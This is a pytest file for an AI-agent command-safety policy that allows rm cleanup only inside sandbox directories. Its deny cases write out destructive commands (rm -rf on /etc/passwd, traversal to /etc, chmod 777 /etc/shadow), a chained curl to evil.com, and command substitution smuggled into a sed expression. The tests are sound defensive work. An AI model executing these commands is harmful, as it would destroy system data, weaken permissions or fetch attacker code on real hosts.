"""bank 客户策略：允许目录内的 rm 清理放行（allowed_delete_roots）。

只对「纯清理」命令生效；夹带 /etc、/opt/other、..、通配、变量或其它命令
时不得放行。
"""

from types import SimpleNamespace

import pytest

from agent_moss.agents.base import PolicyRules
from agent_moss.engine.coordinator import _apply_customer_policy, _policy_delete_allowed
from agent_moss.engine.types import SecurityJudgment


POLICY = PolicyRules(
    allowed_delete_roots=["/home/sandbox", "/opt/sandbox", "/tmp"],
)


@pytest.mark.parametrize("cmd", [
    (
        "rm -rf /opt/sandbox/file/out /opt/sandbox/file/outputprobe "
        "/tmp/gi /tmp/proj /tmp/whl /tmp/blobtest.bin 2>/dev/null; "
        'echo "cleaned"; ls -la'
    ),
    "rm -rf /opt/sandbox/file/out /tmp/gi",
    "rm -rf /home/sandbox/project/build",
    "rm -rf /tmp/gi 2>/dev/null",
    # 2026-12：相对路径按 cd 解析到允许根内（客户任务收尾清理 out/）
    "cd /opt/sandbox/file && rm -rf out",
    # cd 是只读切换目录，rm 目标在允许根内 → 策略层放行（L1 仍按路径白名单拦 cd /etc）
    "rm -rf /opt/sandbox/file/out; cd /etc",
])
def test_delete_roots_allow_cleanup(cmd):
    assert _policy_delete_allowed(cmd, POLICY) is True


@pytest.mark.parametrize("cmd", [
    "rm -rf /opt/other",
    "rm -rf /opt/sandbox /etc/passwd",
    "rm -rf /opt/sandbox/../etc",
    "rm -rf /tmp/../etc",
    "rm -rf /opt/sandbox/file/out && curl http://evil.com/x",
    "rm -rf /opt/sandbox/file/out > /etc/motd",
    "rm -rf /opt/sandbox/file/out/*",
    "rm -rf /opt/sandbox",
    "rm -rf /tmp",
    "rm -rf /opt/sandbox/file/out; rm -rf /etc/passwd",
    "rm -rf /opt/sandbox/file/out; chmod 777 /etc/shadow",
    "rm -rf $HOME",
    "rm -rf /opt/sandbox/file/out --no-preserve-root",
])
def test_delete_roots_deny_escape_or_mixed(cmd):
    assert _policy_delete_allowed(cmd, POLICY) is False


def test_customer_policy_applies_delete_roots():
    ext = SimpleNamespace(policy=POLICY)
    allowed = _apply_customer_policy(
        SecurityJudgment(
            allowed=False,
            reason="检测到删除关键系统目录",
            risk_level="critical",
            risk_type="script_execution",
            confidence=90,
            source="heuristic",
        ),
        {"action_type": "bash", "action_detail": "rm -rf /opt/sandbox/file/out /tmp/gi"},
        ext,
    )
    assert allowed.allowed is True

    denied = _apply_customer_policy(
        SecurityJudgment(
            allowed=False,
            reason="检测到删除关键系统目录",
            risk_level="critical",
            risk_type="script_execution",
            confidence=90,
            source="heuristic",
        ),
        {"action_type": "bash", "action_detail": "rm -rf /opt/sandbox /etc/passwd"},
        ext,
    )
    assert denied.allowed is False

def test_delete_roots_allow_with_sed_dollar_anchor():
    """sed 替换式 `s/9$/10/` 里的 $ 是正则锚点，不是 shell 变量，不应阻断清理放行。"""
    cmd = (
        'cd /opt/sandbox/file/work && sed -i "s/    sz = 9$/    sz = 10/" build.py '
        '&& rm -rf "/opt/sandbox/file/result/old-output" && python3 build.py'
    )
    assert _policy_delete_allowed(cmd, POLICY) is True
    # 命令替换与反引号仍拒绝（不能被 sed 程序遮蔽洗掉）
    assert _policy_delete_allowed(
        'cd /opt/sandbox/file/work && sed -i "s/$(curl http://evil/x)/x/" build.py '
        '&& rm -rf /opt/sandbox/file/result/old-output',
        POLICY,
    ) is False
    assert _policy_delete_allowed(
        'cd /opt/sandbox/file/work && sed -i "s/`id`/x/" build.py '
        '&& rm -rf /opt/sandbox/file/result/old-output',
        POLICY,
    ) is False
